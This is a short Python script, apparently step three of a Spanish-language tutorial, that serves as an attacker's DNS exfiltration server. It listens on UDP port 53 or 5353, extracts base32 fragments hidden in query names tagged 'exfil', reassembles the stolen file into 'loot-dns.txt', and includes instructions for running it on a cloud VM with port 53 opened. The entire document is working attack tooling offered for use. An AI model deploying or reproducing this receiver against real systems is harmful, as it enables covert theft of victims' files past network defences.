#!/usr/bin/env python3
"""servidor_dns.py — el buzón del atacante (Paso 3)

Escucha consultas DNS, extrae los fragmentos escondidos en los nombres
y reensambla el archivo robado.

Local:   python3 servidor_dns.py            (puerto 5353)
VM GCP:  sudo PUERTO=53 python3 servidor_dns.py
         (e2-micro free tier + firewall UDP 53 abierto)
"""
import socket
import base64
import os

PUERTO = int(os.environ.get("PUERTO", 5353))
buf = {}

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.bind(("0.0.0.0", PUERTO))
print(f"[*] buzón DNS escuchando en :{PUERTO} — esperando víctimas…")

while True:
    datos, origen = sock.recvfrom(512)
    # El nombre consultado empieza en el byte 12: etiquetas [len][texto]...
    i, partes = 12, []
    try:
        while datos[i] != 0:
            n = datos[i]
            partes.append(datos[i + 1:i + 1 + n].decode())
            i += 1 + n
    except (IndexError, UnicodeDecodeError):
        continue

    if "exfil" not in partes:
        continue

    if partes[0] == "fin":
        texto = "".join(buf[k] for k in sorted(buf))
        pad = "=" * ((8 - len(texto) % 8) % 8)
        contenido = base64.b32decode((texto + pad).upper())
        open("loot-dns.txt", "wb").write(contenido)
        print(f"\n[+] EXFIL COMPLETO desde {origen[0]}: {len(buf)} fragmentos → loot-dns.txt")
        print("─" * 50)
        print(contenido.decode(errors="replace"))
        print("─" * 50)
        buf.clear()
    else:
        buf[int(partes[0])] = partes[1]
        print(f"  · fragmento {partes[0]} ← {origen[0]}", end="\r")
